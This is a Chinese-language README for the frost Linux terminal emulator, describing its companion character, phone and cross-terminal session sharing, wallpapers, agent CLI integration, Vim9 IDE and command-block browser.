# frost

新版 Shared Eva 默认启用，由 JWM 随图形会话启动共享协调器。Anvil、Forge、Ember、Frost 和已启用共享模式的 Aether 连接同一协调器。设置 `eva_companion_enabled = false` 并重启窗口可关闭。旧本地 Organism 仅在显式关闭 Shared Eva 后使用。

想遛一遛 Eva？点右上角的 **Eva**，勾选 **Follow mouse**，关掉面板后在本地终端里移动鼠标。无需按住鼠标键。Eva 会追到光标旁，靠近边缘时会换边。移出终端区或取消勾选就恢复平常的显示方式。开关只在当前窗口生效，默认关闭，不影响跨窗口跟随。静态或系统减少动画时，位置直接更新。

常驻角色会根据可用空间切换 40×22、16×6 和 9×4 三档尺寸。缩放时保留当前动作，最小一档也能完整显示任务标记。连接支持任务状态标记的协调器后，Eva 会用 `RUN`、`REVIEW?`、`FAIL`、`OK` 区分当前任务的运行、待审阅、失败和短暂成功反馈。运行中的点不代表完成进度。等待审阅时 Eva 会睁大眼睛。任务失败后，雨点会停，失败标记会保留到状态变化。旧版协调器仍可显示普通姿势。

Eva 工作卡提供十段全屏 ASCII 动画。选 **Paper plane** 看 Eva 追着纸飞机转头，选 **Rain shelter** 看它撑伞躲雨。按 **Esc** 可提前返回。舞台会随窗口大小切换布局。播放中开启减少动态效果会停在当前姿势，到时自动退出。表演使用当前皮肤，不会发送对话或运行命令。

frost 是一个面向 Linux 的现代终端模拟器，使用 Rust、iced 和 wgpu 构建。它把多标签、分屏、屏幕与回滚搜索、会话恢复和 GPU 渲染放进一个轻量桌面应用，同时默认收紧远程终端可触达的宿主能力。

左右侧栏靠近终端的分隔线可拖动调整宽度，悬停时显示水平调整光标。导航与 Inspector 分别记住宽度；折叠、重新展开或暂时缩窄窗口不会丢失偏好。窗口较窄时优先保留终端空间，右侧 Inspector 继续使用抽屉模式，其左边缘同样可拖动。调整不切换键盘焦点；松开鼠标、离开窗口或失去焦点会结束拖动。可选配置 `sidebar_width`（240–360）和 `inspector_width`（最小 96）使用逻辑像素。右栏的最大宽度随窗口变化，并排显示时给终端区域保留至少 128 个逻辑像素。省略配置时沿用响应式默认值。

默认工作区采用紧凑布局：42px 顶栏、48px 工具轨、49px 会话标题和 36px 工具栏，减少边框与留白，把空间还给真实终端；终端字号和输入法仍由原生终端管理。较大的 UI 字号会单独增高相应控件。尺寸、原生视口预算及验证范围见 [紧凑工作区说明](docs/compact-shell.md)。

## 用手机操作终端

Linux 下使用带有 `terminal` 子命令的 `jwm-remote`。在可信 Wi-Fi 内用同一用户启动共享，手机扫码并输入 8 位配对码，即可查看已打开的 Frost 标签。

```bash
jwm-remote terminal serve --apps frost --allow-lan
```

新版手机页面在只读时可点顶部放大镜暂停并查找画面，关闭查找即可恢复实时输出。启用输入后，点键盘按钮可固定方向与翻页键，输入框上方会显示草稿的 UTF-8 字节数。连接恢复后请重新核对目标。

需要操作时加 `--allow-input`，再在手机上核对目标并启用输入。输入直接送到选中的终端，可能以当前用户身份执行命令。电脑按 Ctrl+C 停止共享。敏感会话可用 `JTERM_REMOTE=off frost` 单独启动。跨网络或跨机器使用请看[五终端公网中继与手机配对](https://github.com/beamiter/jwm/blob/HEAD/docs/terminal-remote.zh-CN.md)。

## 跨终端共享一个标签

Linux 上需要支持 `terminal session` 的 `jwm-remote`。如果本机已运行五终端手机服务，可以直接使用。否则，在一个单独的终端运行 `jwm-remote terminal session serve`。要允许协作者输入，启动服务时加 `--allow-input`。

1. 右键单击要共享的 Frost 标签，选 **Share / Manage Session…**。分屏时只共享选中的窗格。核对预览，选 `1` 只读、`2` 提案或 `3` 编辑。编辑允许以你的账户执行命令，需输入 `edit` 确认。回车接受默认会话名。
2. 在管理页点 **5 补齐**，其余四端中缺少的镜像会在本机打开。只想开 Ember 时，点 **Ember** 或输入 `ember` 并回车。也可用 ↑↓ 选择、Enter 确认。请保持源标签运行。
3. 镜像顶栏显示「直接输入」时，按键会发往源窗格。`Ctrl+O` 查看成员和按键，在信息页按 `Tab` 可切换「本地只看」，按 Esc 返回。`Ctrl+T` 申请或释放专注输入，`Ctrl+G` 切换到提案板，默认回车只发布想法。`Ctrl+Q` 仅断开当前镜像。
4. 要结束共享，在原标签重开 **Share / Manage Session…**，选择结束并按提示确认。单独关闭管理标签不会结束共享。

如果要在已有窗口接入，右键该窗口的普通终端标签，选 **Mirror Shared Session**。只有一个本机共享时会直接打开，有多个时可选择。

新版 `jwm-remote` 支持 **Ctrl+F** 本地搜索输出，↑↓ 切换匹配行，PgUp 加载更早的历史，Esc 返回。新版源窗格支持 Shift+← 等组合键。源端管理页选 **p** 可暂停镜像和 agent 输入，选 **u** 并输入 `edit` 恢复。镜像显示「输入已恢复」后按 Ctrl+G 继续。选 **+** 可以给当前共享续时。

### 从命令行打开其余四端

在同一账户的图形桌面另开一个 shell，逐行运行。按应用、PID 和窗格号核对源标签，用列表中的窗格 ID 替换 `PANE_ID`，再用共享回执里的会话 ID 替换 `SESSION_ID`。已有共享可跳过第二行。

```bash
jwm-remote terminal session list
jwm-remote terminal session share PANE_ID --role edit --minutes 120
jwm-remote terminal session open SESSION_ID
jwm-remote terminal session status SESSION_ID
```

只有一个 Frost 共享时也可以用 `jwm-remote terminal session open frost`。默认跳过在线的同名终端，显示名由参与者自报。加 `--to ember` 另开一个 Ember，加 `--to all` 另开四个窗口。对照源标签的新输出确认同步，详见[核对在线成员和排列窗口](https://github.com/beamiter/jwm/blob/master/docs/terminal-session.zh-CN.md#从当前标签打开其余四端)。

## 启动与输入

运行 `frost --terminal` 在当前目录直接进入 Shell，也可用 `frost --terminal "$HOME/项目"` 指定已有目录。目录名以 `-` 开头时用 `frost --terminal -- -demo`。这个窗口跳过欢迎页，不恢复或覆盖上次的会话布局。窗口里的本地 shell 运行 `vim` 时使用终端显示，仍会加载自己的 vimrc 和插件。随时可手动打开 Vim9 IDE。该选项单独使用，不改变已保存的设置。

在 JVide 的「终端」面板点 Frost 这一行的「新窗查看」，可以在新窗口只读查看磁盘文件。
也可以执行 `jvide --host frost --view --at 42:8 -- src/app.py`。原窗口保留未保存的编辑。

`frost -d DIR -e PROGRAM [ARG...]` 在新窗口的首个终端直接启动指定程序。
目录可省略，长选项为 `--working-directory` 和 `--execute`。
程序后的参数原样传入。该窗口不恢复或覆盖已保存的布局，新标签仍启动常规 shell。

在本地交互式 shell 里执行 `jvide --tui 文件名`，兼容的 JVide 会把文件名与状态标记显示在标签页和窗口标题中。
工作区标题、终端侧栏和最近会话列表会按实际字体宽度保留状态标记和文件名开头。
窄标签先收起 `JVide` 前缀。比如 `JVide [E+] · 订单明细.tsx` 可以缩为 `[E+] 订….tsx` 或 `E+订….tsx`。
再窄时优先显示文件名开头，方便区分多个同类型文件。悬停可查看完整文件名和标记含义。
带有 `[+]`、`[*]` 或 `[SH*]` 的标题用主题强调色提示未保存的修改。`[SH]` 使用普通文字色。
文字颜色会随背景调整。

退出 Vim 后恢复原来的标题，手动重命名和隐藏标题仍优先。宿主通过 `JTERM_JVIDE_TUI=title-v1` 告知 JVide 可以保存和恢复窗口标题。该标记不会传给原生 IDE、远程连接启动器和一次性命令。要关闭标题同步，可在 `~/.vimrc.before` 中添加 `let g:jvide_terminal_title = 0`。

从 tmux、screen、Zellij 或编辑器内嵌终端直接运行 `frost --terminal`，
新开的本地交互式 shell 会移除外层终端的会话标记。JVide 可以直接同步新窗标题和明暗。
SSH 会话、显式命令和为子进程单独指定的环境变量保持原样。

在 JVide 文件栏点「终端」再选「内嵌」，也可按 `Space vT s`。标题变为 `JVide [SH]`。有可公开显示的普通文件尚未保存时，
标题为 `JVide [SH*]`。这两种标题都不含文件名、目录或命令。窄标签可缩为 `SH`、`SH*`，
极窄时优先保留星号。悬停可查看含义。按 `F8` 隐藏终端后恢复编辑标题。
要关闭这两种标记，在 `~/.vimrc.before` 中设置 `let g:jvide_terminal_title_shell = 0`。

运行测试或构建后，点内嵌终端标题里的「导入报错」。在诊断栏点「原终端」或按 `s` 可回到同一进程，按 `F8` 返回列表。
点「刷新」重新读取输出，点「清除」收起这批诊断。旧结果仍保留在列表历史里。
从源码窗口按 `Space vj` 回到 quickfix 对应的终端，按 `Space vg` 刷新报错，按 `Space vx` 清除这批报错。
操作当前窗口的位置列表时，分别使用 `Space vJ`、`Space vG`、`Space vX`。

编辑文件时，JVide 显示当前文件名，最多带一个状态标记。`[+]` 表示当前文件有未保存的修改。
当前文件未修改时，若其他可公开显示的本地文件有修改，标题会显示 `[*]`。
这两种标记都未显示时，`JVide [RO] · main.rs` 表示 Vim 为当前文件设置了
`readonly` 或 `nomodifiable`。在 `~/.vimrc.before` 中设置
`let g:jvide_terminal_title_readonly = 0` 可隐藏 `[RO]`，设置
`let g:jvide_terminal_title_others = 0` 可隐藏所有标记中的星号。

`JVide [E] · main.rs` 表示当前文件有终端报错，`[W]` 表示有警告。JVide 只检查当前 quickfix 列表和当前窗口位置列表中已导入的终端诊断。
同一文件有多条诊断时，错误优先。标题不含诊断正文。
编辑后仍会显示诊断，`[E+]`、`[W+]` 表示当前文件未保存，`[E*]`、`[W*]` 表示另一个文件未保存。
窄标签可缩为 `E+` 或 `W*`，只够一个字符时保留 `+` 或 `*`，颜色仍表示诊断级别。悬停可同时查看两种状态。
在 `~/.vimrc.before` 中设置 `let g:jvide_terminal_title_diagnostics = 0` 可隐藏诊断字母，保留未保存标记。

Frost 会复核 JVide 自动标题。收到以点开头的文件名、`id_ed25519` 等凭据名或 `client.pem` 等密钥文件名时，只显示 `JVide`。如果传来的文件名带有目录、不可见格式字符或超过 48 个 Unicode 字符，也会隐藏文件名和状态标记。普通 Shell 标题和手动命名保持原样。

本地交互式 shell 启动时还会按终端配色设置 `JTERM_JVIDE_BACKGROUND=light` 或 `dark`。JVide 启动时据此选择浅色或深色背景。使用支持 OSC 回报的新版 Vim 和内置 Spacemacs 配色时，切回编辑窗口会重新读取当前窗格的明暗。旧版 Vim 可新开标签页获取更新。若希望固定背景，可在 `~/.vimrc.before` 中设置 `let g:vimrc_background = 'dark'` 或 `'light'`。

编辑本地文件时，按 `Space vt` 在项目根目录打开新的 Frost 窗口。按 `Space vT` 或执行 `:JVideTerminals` 可选择五个终端之一，按 `Tab` 切换项目根目录与当前文件目录，按回车打开新窗口，按 `Esc` 返回编辑。也可按 `s` 在 Vim 内打开该目录的本地 shell，用 `F8` 隐藏或恢复会话。

打开空白 Block 终端就可以直接输入，第一条命令仍由底部的 Shell 处理。
点击 **Use this shell** 可收起欢迎区，继续使用当前终端。**Connect over SSH**
打开远程主机选择或配置提示，**New shell** 在新标签中打开终端。
可用空间不足时显示精简提示。开始输入后，引导会自动消失。

在欢迎页右上角点主题名或按 **Ctrl+Shift+F6** 打开四列三行的十二款壁纸预览。用方向键浏览，按 **Enter** 应用，按 **Esc** 取消。也可以点主题名两侧的箭头快速切换，或在 **Appearance & Terminal → Wallpaper** 中选择。Frost 会记住选择。 鼠标悬停或用方向键浏览时，大背景会同步预览。点击或按 Enter 才会保存，Esc 取消并恢复当前壁纸。

默认的 **Winter** 会飘雪，**Christmas** 有走动的驯鹿，**Aura** 的四色光晕每 6.4 秒呼吸一次。还可以选 **Rain** 雨夜玻璃、**Aurora** 北极光、**Sakura** 飘落的樱花、**Ocean** 深海、**Meteors** 流星雨，或让 **Daylight** 随本机时间在昼夜之间变化。配置文件中的 `welcome_theme` 使用小写主题名，例如 `welcome_theme = "aurora"`。

**Dunes** 展示暮色沙丘与流沙，**Fireflies** 展示林间萤火，**Orbit** 展示行星与星轨。配置名称分别是 `dunes`、`fireflies`、`orbit`。

Block、Chat、Unified 和 Shell 默认沿用选中的背景，即使跳过欢迎页也生效。取消勾选 **Keep background** 或设置 `workspace_wallpaper = false` 可让壁纸只在欢迎页显示。工作时背景会变淡。Codex CLI 等程序进入备用屏幕后，使用默认底色的区域仍能看到壁纸。程序指定的 ANSI 彩色底色、反色和选区仍照常绘制。通过 OSC 11 修改整个终端底色或进入内置编辑器时会让出背景。

按 `Ctrl+Shift+P` 打开命令面板，输入 `wallpaper:` 或 `壁纸：` 浏览 12 个场景。每行都有中英文名，**Current** 标出当前选择。输入 `wallpaper:aurora`、`壁纸：极光` 或 `极光` 可直接定位。也可输入部分名称，如 `壁纸：花`。按 Enter 保存场景并显示工作区壁纸，保留已有的动画偏好。按 Esc 取消。指定的场景不存在时，回车不会执行其他命令。

用 `wallpaper:show`（显示壁纸、**Show wallpaper**）和 `wallpaper:hide`（隐藏壁纸、**Hide wallpaper**）控制工作区背景。重复执行同一操作时，显示状态保持不变。这些命令和各场景的英文 ID 都可自定义快捷键，默认不占用按键。

在命令面板（`Ctrl+Shift+P`）中搜索 `壁纸动画`、`切换壁纸动画` 或 **Toggle wallpaper animation**，即可暂停或恢复欢迎页和工作区的动画。也可在设置中取消勾选 **Animate wallpaper**，或设置 `wallpaper_animation = false`。默认开启动画，可为 `wallpaper:motion` 自定义快捷键。

暂停会保留画面，换主题、隐藏再显示壁纸或重启后仍沿用该偏好。壁纸和宠物动画可分别控制。恢复播放时仍遵循系统减少动态效果的设置。Daylight 在静止时仍按分钟更新，日出和日落时湖面的两处倒影会逐渐交替。

命令面板还提供 **Toggle workspace wallpaper**、**Next wallpaper** 和 **Previous wallpaper**，分别支持搜索“切换壁纸”“下一张壁纸”“上一张壁纸”。前后切换会启用工作区背景，并记住场景，跳过欢迎页也可使用。**Copy current directory**（“复制当前目录”）按当前聚焦窗格和会话上下文的隐私规则复制目录，并显示结果提示。私密标签和受管理的远程会话不提供该复制。四项操作不占用默认快捷键，可选命令 ID 为 `wallpaper:toggle`、`wallpaper:next`、`wallpaper:previous`、`edit:copy_directory`。

移动鼠标可以轻轻拨动雪花或带动光晕，移出窗格后恢复。输入、滚动、终端连续输出或渲染繁忙时会降低动画帧率，空闲后自动恢复。窗口失焦、开启系统减少动态效果或选择静态模式时会暂停动画。**Daylight** 在静态模式下仍会按分钟更新天空。

Shell、Block、Unified 和 Chat 使用同一套终端配色。双击可选取路径和行号、网址、命令参数或中文词段。按住第二次点击向两侧拖动，可以整词扩展或缩回选区。普通文件预览会等待双击判定，避免选词时打开侧栏。Ctrl 点击仍可直接操作。

## Codex IDE

点击左侧搜索下方的 [Codex IDE 对话图标](docs/CODEX-IDE.md)，确认项目并启动会话。
从私密标签新打开 Codex IDE 时，项目路径留空，请手动选择目录。
也可按 `Ctrl+Shift+P`，输入 `codex ide`，选择 **Show Codex IDE**。可自定义快捷键 `codex_ide:show`。搜索 `codex cli` 则定位到 CLI 会话列表。
在 **会话文件 → 按提问** 中搜索提问或路径，打开当时的变更，按 `Esc` 返回。
要连续审查最新变更，选择 **仅变更 → 下一未阅 · 全索引**，然后点 **已阅并下一项**。

## 在新标签打开 Codex CLI 或 agy CLI

在非私密的本地终端按 `Ctrl+Shift+P`，搜索 `open codex` 或 `open agy`，选择 **Open Codex CLI in new tab** 或 **Open agy CLI in new tab**。
如果当前显示的是 Codex IDE、聊天或任务，请先返回目标终端。
新标签使用当前终端进程的本地工作目录，直接启动已安装的 `codex` 或 `agy`。不会发送提问，也不会向原终端写入命令。
如找不到程序，请把安装目录以绝对路径加入桌面应用的 `PATH`。远程会话或无法核实本地目录时不会启动。
可自行绑定 `agent:launch:codex` 和 `agent:launch:agy`，默认不占用快捷键。

若想继续最近一次对话，在命令面板搜 `resume codex` 或 `resume agy`。**Resume Codex CLI in new tab** 和 **Resume agy CLI in new tab** 分别在当前本地目录运行 `codex resume --last` 和 `agy --continue`。由 CLI 按自身规则选择会话，可能要求登录或提示没有记录。不会自动发送草稿。可绑定 `agent:resume:codex` 和 `agent:resume:agy`。

## Agent Workspace

在托管的 CLI 会话中按 `Ctrl+]` 可分离当前视图，让进程继续运行。在同一台机器、同一用户
和同一 Workspace 状态目录下，运行 `frost --jterm-live-sessions --table` 查看会话，
或运行 `frost --jterm-reattach --pick` 按编号接回已分离的终端。输入编号再按回车，
按 `Esc` 或 `q` 可取消。Anvil、Forge、Ember、Frost 和 Aether 都支持这两个选项。
如果原进程已经重启或被其他视图接回，请重新打开列表选择。

会话较多时，给上面任一命令加上 `--filter "codex 发布"`。
每个词都要出现在提供方、标题或运行编号中，英文忽略大小写，终端输出不参与筛选。
例如 `frost --jterm-reattach --pick --filter "codex 发布"` 会从 1 开始给匹配的已分离会话编号。
即使只匹配一个会话，也要输入编号并按回车才能接回。

展开左侧 **Agent Workspace**，点带终端图标的 **Codex CLI**，即可只看 Codex CLI 会话。
也可按 `Ctrl+Shift+P`，输入 `codex cli`，选择 **Show Codex CLI conversations**，直接定位到侧栏搜索框。
项目、搜索词、置顶和活动筛选会保留。再点一次 **Codex CLI**，恢复之前的会话类型和提供方。
筛选不会启动或恢复会话。要自定义快捷键，绑定 `agent_workspace:codex`。

左侧常驻会话导航统一列出 CLI 会话、共享 API 对话、任务和普通终端。点击后在中央打开对应的真实终端或原生对话；API 草稿、历史、置顶和阅读位置由共享存储管理。CLI 会话可用 **Ctrl+]** 脱离，并在另一终端界面重新连接同一受管 PTY。任务视图默认开启，显式关闭配置仍保留。

Codex 任务提供受来源校验的 **Resume native** 和历史分页；Claude 原生任务支持同一 provider session 的多轮继续。原生任务仍由当前 app 进程管理，终端 fallback 不声明转移同一原生会话。完整边界、冲突处理与验证方法见 [Agent Workspace guide](docs/agent-workspace.md)。

在会话侧栏打开远端工作区，连接已验证的 SSH 主机后，在 **Project working set** 输入
远端项目的绝对路径。选择 **View terminal screen** 查看当前画面，或在原端释放写入权后
选择 **Continue terminal here** 续接原终端。可用 **Detach terminal** 交还写入权。
远端需运行支持项目续接的 `jterm-sessiond`。

Eva 协调器支持对话压缩时，可在近期完整对话之外携带更早回合的有界摘录。
工作卡显示压缩回合数，在 **Earlier exchanges used** 中列出原始 turn ID。
会话清理、暂停及来源授权撤销会同步清除相关显示。

## 原生 Vim9 IDE

使用 Vimrc v17 时，先在 `~/.vimrc.local` 里用 `g:vimrc_tests` 为项目指定测试命令，详见 [pytest 示例](docs/VIM9_IDE.md#simple-plugin-workbench)。
保存文件后按 **Ctrl+Shift+P**，输入 `>tests`，选择运行光标所在的测试、当前文件或整个项目的测试。
也可以重跑上次测试、查看结果、跳到上一个或下一个失败位置。
测试结果进入 quickfix 列表后，再次打开命令面板，输入 `&failed` 可直接跳到项目内其他文件的匹配项。
最后一行打开完整列表。纯终端 Vim 也可按默认的 **空格 Tn** 运行光标所在的测试，按 **空格 Tr** 查看结果。

在 Frost 的本地交互式命令提示符直接运行 `vim 文件`，会在当前 GUI 的原标签页内显示原生 buffer 编辑器。文件参数、`+行号`、当前目录与退出码继续遵循 Vim。退出 Vim 后回到发起命令的 shell。`[vim9] auto_gui = false` 可关闭自动进入，`JTERM_VIM9_AUTO_GUI=0 vim 文件` 可临时使用原终端显示。批处理和重定向输入仍使用普通 Vim。

普通模式和插入模式下，滚轮按悬停的 Vim 分屏滚动，触摸板保留小数行增量。GUI 在等待 Vim 确认前即可按像素移动文字，并用确认帧重定位剩余小数位移。状态行和其他分屏保持固定。`virtualedit=block` 或自定义鼠标点击映射不会关闭像素滚动。

普通模式短距离移动光标或用键盘滚动时，GUI 在 Vim 确认后平滑过渡。长距离跳转、切换分屏、输入与补全立即定位。长补全列表也采用原生圆角高亮与滚动条。`smooth_scroll = false` 可关闭光标、键盘滚动和离散滚轮动画，触摸板仍保留像素精度。

运行 `frost --ide [项目目录或文件]`，或点击终端工具栏的 **Vim9 IDE**，打开基于真实 Vim 9 的独立 iced/WGPU 编辑窗口。默认只显示现代 GUI buffer：工具栏、GUI buffer 标签、附加状态栏、项目侧栏和构建/诊断面板均默认关闭，可在配置的 `[vim9]` 下逐项开启。`native_buffer = true` 独立保持 GUI 文本、RGB 高亮和光标渲染。模糊快速打开（Ctrl+Shift+P）、行列跳转（Ctrl+Shift+G）、位置后退/前进（Alt+Left/Right）、保存及 Vim 原生命令继续可用；Ctrl+Shift+E/J 可临时开关项目/工具面板。关闭窗口会请求 Vim 正常退出，未保存的修改会阻止退出。需要安装 Vim 9，项目搜索需要 ripgrep。普通终端继续使用原有会话、分屏、快捷键和恢复路径。

SimpleCC 的行内类型／参数提示在支持的 `nowrap` Normal、Insert、Replace 视图中使用原生绘制；行尾 CodeLens 和诊断文字可同时显示。提示按 Vim 提供的显示列排布，源码仍保留原 UTF-8 字节位置，提示不会写入文件或撤销历史。字体缩放、分屏裁剪、光标和输入法候选框使用同一坐标；提示增删无须编辑源码即可刷新。含行内提示的分屏由 Vim 处理普通鼠标点击，支持的精细滚动仍可用。换行、Visual 选区、above/below/right 排列及无法准确表达的裁剪继续使用兼容视图。使用 `:SimpleCCInlayHints` 切换提示，`:VimrcWorkbench` 查看独立的 Inline hints 能力状态。

启动方式、操作、可选语言服务及测试命令见 [Vim9 IDE 文档](docs/VIM9_IDE.md)。

按 Ctrl+Shift+P 后输入 `>` 可筛选编辑器命令，例如 `>vertical split`、`>format` 或 `>保存`。列表显示快捷键及暂不可用的原因，执行前会重新检查当前 Vim 状态；普通文件查询、`path:line:column` 和 `:line:column` 保持原用法。文件名以 `>` 开头时加 `./` 前缀。

搭配 [Vimrc v15](https://github.com/beamiter/vimrc)，在普通模式按 Ctrl+Shift+P，输入 `%config` 查找其他已打开的本地缓冲区，或输入 `=unused` 查看当前文件的诊断。Frost 最多列出八条匹配结果，用方向键、翻页键或滚轮选择后按回车跳转，也可以直接点击。按 Ctrl+O 返回原位置。最后一行会把查询带入完整的 Vim 面板，只输入 `%` 或 `=` 再按回车也可打开面板。

输入 `@main` 并回车，可在当前文件的符号列表里继续筛选 `main`。也可以用 `#Client` 查工作区符号，用 `!retry` 搜索项目文本，用 `./@main` 查找同名文件。如果 Vimrc 支持扩展查询，输入 `]main` 对比分支，`$fix` 查提交，`+retry` 搜索改动文件。完整前缀表见 [Simple 工作台指南](docs/VIM9_IDE.md#simple-plugin-workbench)。

编辑区正文通过独立 GUI buffer 协议交给 iced 直接绘制：使用 Vim 的
`guifg`、`guibg`、`guisp` 真彩色样式、粗体/斜体、下划线/波浪线和选区，
不从终端 ANSI 色号取色。状态栏显示 **GUI buffer · RGB**；复杂 Vim 视图
会显示 **Compatible view** 及原因，并使用原有显示路径。Ctrl+滚轮只改变
当前 IDE 进程的字体，不修改其他终端或侧栏的字号。

## 终端模式

在设置的 **New tab · Ctrl+Shift+T** 中选择新标签的默认模式。顶栏切换当前标签及其分屏的视图，原有进程继续运行。切回已打开的标签时保留该标签的模式。

复制标签或将分屏拖回标签栏时，新标签沿用来源标签的模式和标题隐藏设置。将标签拖入另一标签的分屏时，所有窗格使用目标标签的模式。只要任一标签隐藏了标题，合并后的标签就显示 **Private**，再次拆开时两个标签都保留隐藏设置。分屏标题栏也会隐藏目录、仓库和命令，单个窗格的关闭确认框仍会提示正在运行的进程。

- **Shell** 使用原生终端网格，在滚屏内直接输入。
- **Block** 按命令分块，底部保留输入区。
- **Unified** 在连续滚屏中保留命令导航。
- **Chat** 用气泡区分命令和输出，底部保留输入区。

命令面板提供 **New Shell tab**、**New Block tab**、**New Unified tab** 和 **New Chat tab**，按指定模式新建本地标签，并保留原标签和已保存的默认模式。可选快捷键命令为 `session:new_shell`、`session:new_block`、`session:new_unified`、`session:new_chat`，默认不分配按键。

配置文件的 `terminal_mode` 可选 `shell`、`block`、`unified`、`chat`。没有配置模式时默认 Unified；显式模式和旧 `block_mode` 配置保留原有行为。

恢复会话时，每个标签及其分屏保留关闭前的模式。启动时指定 `frost --mode chat` 可为初始标签选择模式，
支持与 `terminal_mode` 相同的四种名称。Ctrl+Shift+T 继续使用已保存的默认设置。
`frost --mode shell --no-restore` 可打开临时窗口，关闭后原有会话记录保持不变。

### Chat 模式

在设置中选择 Chat，或配置 `terminal_mode = "chat"`。短命令在右侧胶囊中显示，输出保持左侧完整列宽，当前 shell 的原始输入区固定在底部；查看历史不会把草稿带走。可选 ASCII 伙伴使用已有的本地状态与动作设置。

Chat 仍只有一个真实 PTY：补全、多行、粘贴、IME 与键盘输入不经过第二个编辑器。底部箭头仅在可验证的 shell 提示符发送一次原生 Enter。`sudo`、`read`、`cat` 等交互程序保留真实输入，`vim`/`top` 的备用屏幕占满原终端；没有可信边界时安全回到原始显示。显式 `terminal_mode` 优先于旧 `block_mode`，两者均未设置时默认 Unified。按钮只在输入队列空闲且原生按键编码为单字节时即时发送；增强多字节协议下请使用原键盘，按钮不会降级编码或延迟重试。详见 [Chat 模式](docs/chat-mode.md)。

## Shared Eva（默认启用）

设置中的 **Shared Eva (next window launch)** 保存并重启窗口后，Frost 接入本地
`jcompaniond`，在左侧导航列表下方呈现唯一的共享身体，无需先打开右侧检查器。八种皮肤沿用共享字符图集，
设置预览保持静态；Follow / Stay / Hide / Recall 操作不写入终端。共享模式失联时隐藏，
不会恢复成本地宠物。原生提交回执不是 GPU 完成或屏幕像素证明；严格物理模式
需 compositor/JWM 支持。配置、边界及验证状态见 [Shared Eva](docs/eva-companion.md)。

## ASCII 数字伙伴（传统本地模式）

每个 Frost GUI 只有一个 ASCII organism。它的生命状态、环境行为、性格、招呼冷却和休息提醒都由窗口持有；切换标签、分屏或关闭一个 pane 时，只改变它陪伴的工作位置，不会诞生另一只。Block 和 Chat 模式不再在每个 pane 的历史与输入之间插入生命体卡片；当前活跃卡片中的身体是唯一展示。传统模式在展开身体与紧凑底栏形态之间二选一，tooltip 只显示文字；设置中的姿态预览出现时，工作区中的身体暂时退场。

显式关闭 Shared Eva 后，ASCII Organism 默认开启，可在设置中关闭，或配置 `ascii_organism_enabled = false`。关闭再打开显示开关会保留本次窗口的生命与性格，但撤销旧命令来源和短暂反应，避免补播。窗口关闭后，生命状态和故事进度结束；伙伴的语气在重启后保持一致。传统本地模式唯一性的范围仍是一个 GUI；跨终端请使用上面默认启用的 Shared Eva，且不要同时运行旧版宠物。

身体只使用当前卡片中光标与全部现有内容之后、可以完整容纳它的空白区域。卡片滚出、裁切、空间不足、选择文本、输入法组合、鼠标报告或图片占用时隐藏；远程、只读和备用屏幕不接管它。输入后立即退避，恢复期限到期后只在当前 pane 重新出现。Full 在共享状态允许的空闲/探索姿态下，沿用四终端的往返节奏，悬停时停住；Calm 保持静止回应；Static 仍显示同一个身体，关闭动画和悬停招呼。静态模式不会变成额外的顶部状态卡。

真实命令完成与 Shell Agent 的工作、等待审批、完成或取消状态继续影响伙伴的姿态。同一状态只计入一次，缺少可靠退出码保持未知；输出暂时安静不代表命令已完成。失败的构建/测试会在有效的本地工作目录与同一日期内继续得到安静守候，恢复后陪伴到 push 完成。换目录、远程上下文或跨日会撤掉不再适用的守候。传统模式详情仍显示有界的退出状态和耗时，tooltip 不再复制一份身体。

设置中的 **Hello / Company / A story / A break** 提供本地文字互动。伙伴有稳定的温和、好奇、俏皮或可靠语气，故事会轮换，问候会尊重正在运行的命令和未解决的失败；休息会清除已积累的提醒时间并安静二十分钟。这些是共享核心内的离线短句与故事，不会调用语言模型或执行 shell 命令。

**Gentle break reminders** 默认关闭。开启后，伙伴只累计前台、本地、近期有人类输入的工作时间，大约四十五分钟后在空闲且可见的位置给出一条文字提示，轮换邀请喝水、活动一下或看看远处。后台 pane 与无人输入的持续输出不会增加工作时间；离开五分钟或恢复自较长暂停后重置。可以选择 **Remind me later (20 min)**，Static 也支持显式开启的文字提醒。

**Automatic** 跟随桌面动画偏好，无法读取时使用 Calm；**Full / Calm / Static** 保留现有含义。`ascii_organism_expanded` 现在只控制传统模式的展开详情，Block/Chat 始终采用活跃卡片内的唯一身体：

```toml
ascii_organism_enabled = true
ascii_organism_expanded = true
ascii_organism_motion = "full"
ascii_organism_care_enabled = false
```

伙伴不会保存命令参数或终端输出。Block 卡片的独立头行、结果标记、目录、耗时、菜单与折叠按钮继续使用原有显示投影；伙伴不插入任何额外终端行，也不改变 PTY 行列、复制内容或真实命令输入。

## 命令块浏览器

工作区标题栏的 **Live** 状态胶囊或 `Ctrl+Alt+F` 打开命令块浏览器。首次打开、清空查询或按
**Reset** 后，即可从新到旧浏览有保留文本的已完成块。查询为空或只有筛选条件时，每块只显示
一个代表行。输入文字后可在命令和输出中搜索，结果保留具体输出行与匹配位置。`Enter` 定位，
`Shift+Enter` 连续查看下一项，`Esc` 关闭。

用 `↑/↓` 逐条选择。按 `Ctrl+↑/↓` 跳到上一个或下一个有匹配的命令块的首条结果，保留所有逐行命中。
到达首尾后继续跳转会循环，只有一个命令块时保持原选择。`Ctrl+Home/End` 跳到整个列表的首条或末条。
预览会高亮该结果中首次匹配的原文，长行会围绕命中位置截取。
按 `F2` 或点击 **Context** 展开或收起上下文。选中输出行时，显示同一命令块内前后各最多两行。
选中命令时，显示该块开头最多两行输出。**Scope** 只限制搜索范围。上下文跟随当前选择，
关闭浏览器或点击 **Reset** 后收起。

复制直接读取索引中的原文，保留大小写和空白，不带界面行号或预览省略号。复制后面板保持打开，终端输入不变。

- 按 `Ctrl+Y` 或点击 **Copy command** / **Copy line**，复制完整命令（包括多行命令）或整条输出行
  （不含行尾换行符）。仅浏览时也可用。
- 按 `Ctrl+Shift+Y` 或点击 **Copy match**，只复制这条结果的首次匹配。例如，忽略大小写搜索
  `error`，选中 `ERROR: read error` 这一行后，复制到的是 `ERROR`。仅浏览或正则匹配长度为零时，此操作不可用。
- 按 `Ctrl+Alt+Y` 或点击 **Copy results**，按列表顺序复制全部结果，包括需要滚动才能看到的条目。
  较新的块在前，同一块中的命令排在输出行前。每项保留完整原文，重复行照常保留，各项间用 LF 分隔。
  只想收集每次测试的第一条错误时，输入 `@cmd:"cargo test" @exit:>0 error`，选 **Out** 并打开 **1 per block**。
  只浏览或只写筛选条件时，每块复制列表所用的那一条命令或输出行。
- 展开上下文后，按 `F3` 或点击 **Copy context**，将完整命令或当前输出行连同上下文一起复制。
  各行用 LF 连接，保留空行，末尾不额外添加换行符。

